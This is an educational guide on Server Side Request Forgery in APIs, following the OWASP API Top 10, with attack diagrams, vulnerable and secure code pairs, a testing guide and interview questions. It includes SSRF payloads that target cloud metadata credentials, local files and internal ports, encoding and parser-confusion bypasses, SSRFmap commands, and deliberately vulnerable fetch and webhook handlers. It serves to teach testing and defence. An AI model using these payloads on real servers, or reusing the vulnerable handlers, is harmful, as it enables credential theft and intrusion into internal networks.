# 🌐 API7:2023 – Server Side Request Forgery (SSRF)

> **OWASP API Security Top 10 – 2023 Edition**
> **Risk Rating:** 🔴 High | **Prevalence:** Increasing | **Exploitability:** Medium

---

## 📑 Table of Contents

1. [What is SSRF?](#what-is-ssrf)
2. [Why is it #7?](#why-is-it-7)
3. [How Does It Work?](#how-does-it-work)
4. [Attack Flow Diagram](#attack-flow-diagram)
5. [Vulnerable vs Secure Code](#vulnerable-vs-secure-code)
6. [Real-World Attack Scenarios](#real-world-attack-scenarios)
7. [VAPT Testing Guide](#vapt-testing-guide)
8. [Tools & Techniques](#tools--techniques)
9. [Prevention & Mitigation](#prevention--mitigation)
10. [Interview Q&A](#interview-qa)
11. [Quick Reference Card](#quick-reference-card)
12. [References](#references)

---

## What is SSRF?

**Server Side Request Forgery (SSRF)** occurs when an API fetches a remote resource based on a **user-supplied URL** without proper validation. The attacker tricks the server into making requests to **unintended destinations** – internal services, cloud metadata endpoints, or other internal infrastructure.

### 💡 In Simple Terms

You go to a coffee shop and ask the barista (server) to fetch you a specific drink from the menu:

- Normal: "Get me a latte" → Barista makes a latte ✅
- SSRF: "Get me the contents of the cash register" → Barista blindly obeys 🚨

The **server** becomes the attacker's proxy, making requests to places the attacker can't reach directly.

### 🧩 Key Concepts

| Term                 | Meaning                                                                               |
| -------------------- | ------------------------------------------------------------------------------------- |
| **SSRF**             | Making the server send requests to attacker-specified URLs                            |
| **Internal Network** | Private network not accessible from the internet (10.x.x.x, 192.168.x.x, 127.0.0.1)   |
| **Cloud Metadata**   | Special internal endpoints in cloud (169.254.169.254) exposing credentials and config |
| **Webhooks**         | User-configured URLs that receive HTTP callbacks                                      |
| **URL Parsing**      | Analyzing and validating URL structure before fetching                                |
| **Allow List**       | List of approved domains/IPs that the server can fetch from                           |

### ⚠️ Why SSRF is More Dangerous in APIs

```
┌──────────────────────────────────────────────────────────┐
│           Why SSRF is Worse for APIs                      │
├──────────────────────────────────────────────────────────┤
│                                                           │
│  MORE COMMON:                                             │
│  ├─ Webhooks (user specifies callback URL)               │
│  ├─ File fetching from URLs (profile pics, imports)      │
│  ├─ URL previews (link unfurling in chat apps)           │
│  ├─ Custom SSO integrations                              │
│  └─ PDF generation from URLs                             │
│                                                           │
│  MORE DANGEROUS:                                          │
│  ├─ Cloud metadata exposes IAM credentials               │
│  ├─ Kubernetes API server accessible internally          │
│  ├─ Docker socket accessible                             │
│  └─ Internal microservices have no auth                  │
│                                                           │
│  HARDER TO LIMIT:                                         │
│  ├─ APIs need to call external services                   │
│  ├─ Egress filtering is often absent                     │
│  └─ Modern apps are inherently connected                 │
│                                                           │
└──────────────────────────────────────────────────────────┘
```

---

## Why is it #7?

1. **Cloud environments** – Metadata endpoints (169.254.169.254) expose IAM credentials.
2. **Microservices** – Internal services often lack auth, trusting the network boundary.
3. **Common patterns** – Webhooks, URL imports, and link previews are everywhere.
4. **Devastating impact** – Can expose cloud credentials, access internal databases, or execute RCE.
5. **Hard to fully prevent** – Can't always restrict outbound traffic in modern apps.

---

## How Does It Work?

### 🎯 Attack Vectors

#### 1. **Internal Port Scanning**

```http
POST /api/profile/upload_picture
{"picture_url": "http://localhost:8080"}

# Server fetches localhost:8080
# Response time reveals if port is open
```

#### 2. **Cloud Metadata Access (AWS)**

```http
POST /api/profile/upload_picture
{"picture_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-default-ssm"}

# Response contains AWS access keys! 🚨
{
    "AccessKeyId": "AKIAIOSFODNN7EXAMPLE",
    "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
    "Token": "AQoDYXdzEJr..."
}
```

#### 3. **Internal Service Access**

```http
POST /api/webhook/create
{"callback_url": "http://internal-admin-panel:3000/api/users"}

# Server makes request to internal admin panel
# Returns internal service data
```

#### 4. **File Access via file:// Protocol**

```http
POST /api/import
{"url": "file:///etc/passwd"}

# Server reads local filesystem! 🚨
```

#### 5. **DNS Rebinding**

```
1. Attacker sets up DNS: evil.com → 203.0.113.1 (normal IP)
2. Server validates URL: evil.com is external ✅
3. Attacker changes DNS: evil.com → 127.0.0.1
4. Server fetches: evil.com → 127.0.0.1 (internal!) 🚨
```

---

## Attack Flow Diagram

### Cloud Metadata Credential Theft

```
┌──────────────┐     ┌────────────────┐     ┌──────────────────────┐
│   Attacker   │     │   API Server   │     │  Cloud Metadata      │
│  (External)  │     │   (In Cloud)   │     │  169.254.169.254     │
└──────┬───────┘     └───────┬────────┘     └──────────┬───────────┘
       │                      │                         │
       │  1. Create webhook   │                         │
       │  with metadata URL   │                         │
       │                      │                         │
       │  POST /graphql       │                         │
       │  createWebhook(      │                         │
       │    url: "http://     │                         │
       │    169.254.169.254/  │                         │
       │    latest/meta-data/ │                         │
       │    iam/security-     │                         │
       │    credentials/")    │                         │
       │─────────────────────►│                         │
       │                      │  2. Server fetches URL  │
       │                      │  (thinks it's a test)   │
       │                      │────────────────────────►│
       │                      │                         │
       │                      │  3. Returns IAM creds   │
       │                      │◄────────────────────────│
       │                      │  AccessKeyId:           │
       │                      │  SecretAccessKey:       │
       │                      │  Token:                 │
       │                      │                         │
       │  4. Returns creds    │                         │
       │  in response!        │                         │
       │◄─────────────────────│                         │
       │                      │                         │
       │  🚨 Attacker now     │                         │
       │  has AWS credentials │                         │
       │  Full cloud access!  │                         │
```

### Internal Port Scanning via SSRF

```
┌──────────────────────────────────────────────────────────────┐
│                   SSRF Port Scanning                          │
├──────────────────────────────────────────────────────────────┤
│                                                               │
│  Attacker sends:                                             │
│    {"url": "http://localhost:22"}      → Timeout (closed)    │
│    {"url": "http://localhost:80"}      → 200 OK (open!) 🚨   │
│    {"url": "http://localhost:3306"}    → Error (MySQL!) 🚨   │
│    {"url": "http://localhost:6379"}    → Data (Redis!) 🚨    │
│    {"url": "http://localhost:8080"}    → 200 OK (app!) 🚨   │
│    {"url": "http://localhost:9200"}    → JSON (Elastic!) 🚨  │
│                                                               │
│  Attacker discovers:                                         │
│  ├─ port 80: Web server                                      │
│  ├─ port 3306: MySQL database                                │
│  ├─ port 6379: Redis (usually no auth!)                      │
│  ├─ port 8080: Internal application                          │
│  └─ port 9200: Elasticsearch (data dump possible!)           │
│                                                               │
│  Internal network map: COMPLETE 🚨                           │
│                                                               │
└──────────────────────────────────────────────────────────────┘
```

---

## Vulnerable vs Secure Code

### ❌ Vulnerable: Unvalidated URL Fetching

```python
import requests

# ❌ VULNERABLE – Fetches any URL the user provides
@app.route('/api/profile/upload_picture', methods=['POST'])
@jwt_required()
def upload_picture():
    picture_url = request.json.get('picture_url')

    # ⚠️ No URL validation at all!
    # Attacker can provide:
    #   http://169.254.169.254/... (cloud metadata)
    #   http://localhost:3306    (internal services)
    #   file:///etc/passwd      (local files)
    response = requests.get(picture_url)

    save_profile_picture(response.content)
    return jsonify({"message": "Picture updated"}), 200
```

### ✅ Secure: Validated URL with Allow List

```python
import requests
from urllib.parse import urlparse
import ipaddress
import socket

# ✅ SECURE – Strict URL validation
ALLOWED_DOMAINS = ['imgur.com', 'gravatar.com', 'i.imgur.com']
ALLOWED_SCHEMES = ['https']
BLOCKED_IP_RANGES = [
    ipaddress.ip_network('127.0.0.0/8'),       # Localhost
    ipaddress.ip_network('10.0.0.0/8'),         # Private
    ipaddress.ip_network('172.16.0.0/12'),      # Private
    ipaddress.ip_network('192.168.0.0/16'),     # Private
    ipaddress.ip_network('169.254.0.0/16'),     # Link-local / Cloud metadata
    ipaddress.ip_network('0.0.0.0/8'),          # Special
]

def validate_url(url):
    """Validate URL is safe to fetch."""
    parsed = urlparse(url)

    # ✅ Check scheme (HTTPS only)
    if parsed.scheme not in ALLOWED_SCHEMES:
        raise ValueError(f"Scheme '{parsed.scheme}' not allowed")

    # ✅ Check domain against allow list
    if parsed.hostname not in ALLOWED_DOMAINS:
        raise ValueError(f"Domain '{parsed.hostname}' not allowed")

    # ✅ Resolve DNS and check IP address
    try:
        ip = socket.gethostbyname(parsed.hostname)
        ip_addr = ipaddress.ip_address(ip)
        for blocked_range in BLOCKED_IP_RANGES:
            if ip_addr in blocked_range:
                raise ValueError(f"IP {ip} is in a blocked range")
    except socket.gaierror:
        raise ValueError("Unable to resolve hostname")

    return True

@app.route('/api/profile/upload_picture', methods=['POST'])
@jwt_required()
def upload_picture():
    picture_url = request.json.get('picture_url')

    try:
        validate_url(picture_url)  # ✅ Validate first
    except ValueError as e:
        return jsonify({"error": str(e)}), 400

    # ✅ Fetch with timeout and size limit
    response = requests.get(
        picture_url,
        timeout=5,                    # ✅ Timeout
        allow_redirects=False,        # ✅ No redirects
        stream=True
    )

    # ✅ Check content type
    content_type = response.headers.get('content-type', '')
    if 'image' not in content_type:
        return jsonify({"error": "Not an image"}), 400

    # ✅ Read limited bytes
    content = response.raw.read(5 * 1024 * 1024)  # Max 5MB

    save_profile_picture(content)
    return jsonify({"message": "Picture updated"}), 200
```

### ❌ Vulnerable: Webhook Without Validation

```javascript
// ❌ VULNERABLE – Accepts any URL for webhook
app.post("/api/webhooks", authenticate, async (req, res) => {
  const { url, event } = req.body;

  // ⚠️ Store any URL as webhook destination
  const webhook = await Webhook.create({ url, event, userId: req.user.id });

  // ⚠️ Test the webhook immediately by sending a request to the URL
  const testResponse = await fetch(url);

  res.json({ webhook, testResponse: testResponse.status });
});
```

### ✅ Secure: Webhook with Full Validation

```javascript
// ✅ SECURE – Comprehensive webhook URL validation
const { URL } = require("url");
const dns = require("dns").promises;
const ipRangeCheck = require("ip-range-check");

const BLOCKED_RANGES = [
  "127.0.0.0/8",
  "10.0.0.0/8",
  "172.16.0.0/12",
  "192.168.0.0/16",
  "169.254.0.0/16",
  "0.0.0.0/8",
];

async function validateWebhookUrl(urlStr) {
  const parsed = new URL(urlStr);

  // ✅ HTTPS only
  if (parsed.protocol !== "https:") throw new Error("HTTPS required");

  // ✅ No localhost or IP addresses directly
  if (parsed.hostname === "localhost") throw new Error("Localhost not allowed");
  if (/^\d+\.\d+\.\d+\.\d+$/.test(parsed.hostname))
    throw new Error("Direct IPs not allowed");

  // ✅ DNS resolution check
  const addresses = await dns.resolve4(parsed.hostname);
  for (const addr of addresses) {
    if (ipRangeCheck(addr, BLOCKED_RANGES)) {
      throw new Error(`IP ${addr} resolves to blocked range`);
    }
  }

  return true;
}

app.post("/api/webhooks", authenticate, async (req, res) => {
  try {
    await validateWebhookUrl(req.body.url);
  } catch (err) {
    return res.status(400).json({ error: err.message });
  }

  const webhook = await Webhook.create({
    url: req.body.url,
    event: req.body.event,
    userId: req.user.id,
  });

  // ✅ Don't send raw response back to user
  res.json({ webhook: { id: webhook.id, event: webhook.event } });
});
```

---

## Real-World Attack Scenarios

### 📌 Scenario 1: Profile Picture SSRF → Internal Port Scan

```http
POST /api/profile/upload_picture
{"picture_url": "http://localhost:8080"}
# Response time: 50ms → Port is open!

{"picture_url": "http://localhost:8081"}
# Response time: 5000ms → Port is closed (timeout)
```

Attacker maps internal network in minutes.

---

### 📌 Scenario 2: Webhook → AWS Credential Theft

```graphql
POST /graphql
{
    "query": "mutation {
        createNotificationChannel(input: {
            channelName: \"ch_piney\",
            notificationChannelConfig: {
                customWebhookChannelConfigs: [{
                    url: \"http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-default-ssm\",
                    send_test_req: true
                }]
            }
        }){ channelId }
    }"
}
```

**Response includes the cloud credentials** → Full AWS account compromise.

---

## VAPT Testing Guide

### 🔍 Step-by-Step Testing

#### Step 1: Identify URL-Accepting Endpoints

```
□ Profile picture upload (URL-based)
□ Webhook creation/testing
□ URL import/fetch features
□ Link preview/unfurling
□ PDF generation from URL
□ File download from URL
□ OAuth/SSO callback URLs
□ XML/HTML import endpoints
```

#### Step 2: Test SSRF Payloads

```bash
# Internal services
http://127.0.0.1:80
http://localhost:8080
http://[::1]:80
http://0.0.0.0:80

# Cloud metadata
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/computeMetadata/v1/

# Internal network scanning
http://10.0.0.1:80
http://192.168.1.1:80

# File access
file:///etc/passwd
file:///etc/hosts

# Bypass techniques
http://2130706433 (127.0.0.1 as decimal)
http://0x7f000001 (127.0.0.1 as hex)
http://017700000001 (127.0.0.1 as octal)
http://127.1 (shortened localhost)
```

#### Step 3: Test Bypass Techniques

```
# URL encoding
http://127.0.0.1 → http://%31%32%37%2E%30%2E%30%2E%31

# DNS rebinding
# Use services like rebind.it

# Redirect bypass
# Host a redirect: evil.com → 127.0.0.1

# URL parser confusion
http://attacker.com@127.0.0.1
http://127.0.0.1.attacker.com
```

### 📋 Testing Checklist

| #   | Test Case                                    | Status |
| --- | -------------------------------------------- | ------ |
| 1   | Can fetch localhost/127.0.0.1?               | ☐      |
| 2   | Can access cloud metadata (169.254.169.254)? | ☐      |
| 3   | Can access internal IPs (10.x, 192.168.x)?   | ☐      |
| 4   | Can use file:// protocol?                    | ☐      |
| 5   | Are HTTP redirects followed blindly?         | ☐      |
| 6   | Are raw responses returned to client?        | ☐      |
| 7   | Is DNS rebinding possible?                   | ☐      |
| 8   | Are URL parsing bypasses handled?            | ☐      |
| 9   | Is HTTPS enforced for external URLs?         | ☐      |
| 10  | Are only whitelisted domains allowed?        | ☐      |

---

## Tools & Techniques

### 🛠️ SSRFmap

```bash
python3 ssrfmap.py -r request.txt -p url -m readfiles
python3 ssrfmap.py -r request.txt -p url -m portscan
```

### 🛠️ Burp Collaborator

1. Generate Collaborator URL
2. Use as SSRF payload
3. Monitor for DNS/HTTP callbacks from the server

### 🛠️ Interactsh

```bash
interactsh-client
# Generates unique URL to detect out-of-band interactions
```

---

## Prevention & Mitigation

### ✅ Best Practices

| #   | Strategy                       | Details                                                       |
| --- | ------------------------------ | ------------------------------------------------------------- |
| 1   | **Allow list domains**         | Only fetch from approved domains                              |
| 2   | **Block internal IPs**         | Block 127.0.0.0/8, 10.0.0.0/8, 169.254.0.0/16, etc.           |
| 3   | **HTTPS only**                 | Don't allow http://, file://, gopher://                       |
| 4   | **Disable redirects**          | Don't follow HTTP redirects                                   |
| 5   | **Validate after DNS**         | Resolve domain then check IP before connecting                |
| 6   | **Don't return raw responses** | Strip/sanitize data from fetched URLs                         |
| 7   | **Network isolation**          | Separate URL-fetching services into isolated network segments |
| 8   | **URL parser**                 | Use well-tested URL parsing libraries                         |

---

## Interview Q&A

### ❓ Q1: What is SSRF and why is it dangerous for APIs?

**A:** SSRF tricks the server into making HTTP requests to unintended destinations. It's particularly dangerous for APIs because modern APIs frequently accept URLs (webhooks, file imports, profile pictures). The server acts as a proxy, allowing attackers to reach internal services, cloud metadata endpoints, or private networks that are protected by firewalls.

---

### ❓ Q2: What is the cloud metadata endpoint and why is it critical?

**A:** Cloud providers (AWS, GCP, Azure) expose a metadata service at `169.254.169.254` that provides instance information, including **IAM credentials**. Through SSRF, an attacker can access this endpoint from the server and steal temporary credentials (AccessKeyId, SecretAccessKey, Token) that grant access to cloud resources. This is one of the most devastating SSRF impacts.

---

### ❓ Q3: Can URL allow-listing be bypassed?

**A:** Yes, through several techniques:

1. **DNS rebinding** – Domain resolves to allowed IP during validation but internal IP at fetch time.
2. **URL parser confusion** – Different parsers interpret URLs differently (`attacker.com@127.0.0.1`).
3. **Open redirects** – Using an allowed domain that redirects to an internal URL.
4. **IP encoding** – `127.0.0.1` encoded as decimal, hex, or octal.

Prevention: Validate after DNS resolution, don't follow redirects, use consistent URL parsing.

---

### ❓ Q4: How do you prevent SSRF in cloud environments?

**A:**

1. Use **IMDSv2** (AWS) which requires a session token for metadata access.
2. Implement **VPC egress rules** to restrict outbound traffic.
3. **Network segmentation** – Place URL-fetching services in isolated subnets.
4. **Service mesh** – Use tools like Istio to control service-to-service communication.
5. **URL validation** – Allow list + IP block list + no redirects.

---

## Quick Reference Card

```
╔══════════════════════════════════════════════════════════╗
║      API7:2023 – Server Side Request Forgery            ║
╠══════════════════════════════════════════════════════════╣
║                                                          ║
║  WHAT:  Server fetches attacker-specified URLs           ║
║  WHERE: Webhooks, URL imports, profile pics, previews    ║
║  HOW:   Internal IPs, cloud metadata, file:// protocol   ║
║  RISK:  Cloud credential theft, internal access, RCE     ║
║                                                          ║
║  KEY PAYLOADS:                                           ║
║    http://169.254.169.254/...  (cloud creds)            ║
║    http://127.0.0.1:PORT      (internal scan)           ║
║    file:///etc/passwd         (local files)             ║
║                                                          ║
║  FIX:   ✅ Allow list domains                            ║
║         ✅ Block internal IP ranges                       ║
║         ✅ HTTPS only, no redirects                       ║
║         ✅ Validate IP AFTER DNS resolution               ║
║         ✅ Don't return raw responses                     ║
║                                                          ║
║  CWE:   CWE-918                                        ║
╚══════════════════════════════════════════════════════════╝
```

---

## References

| Resource                             | Link                                                                                                   |
| ------------------------------------ | ------------------------------------------------------------------------------------------------------ |
| OWASP API7:2023                      | https://owasp.org/API-Security/editions/2023/en/0xa7-server-side-request-forgery/                      |
| CWE-918: Server-Side Request Forgery | https://cwe.mitre.org/data/definitions/918.html                                                        |
| OWASP SSRF Prevention Cheat Sheet    | https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html |
| AWS IMDSv2                           | https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html         |

---

> 📝 **Author's Note:** SSRF in APIs is the gateway to your entire infrastructure. With one well-placed URL payload, an attacker can go from "external user" to "has your cloud credentials." Always validate URLs, block internal ranges, and never return raw responses from fetched URLs!
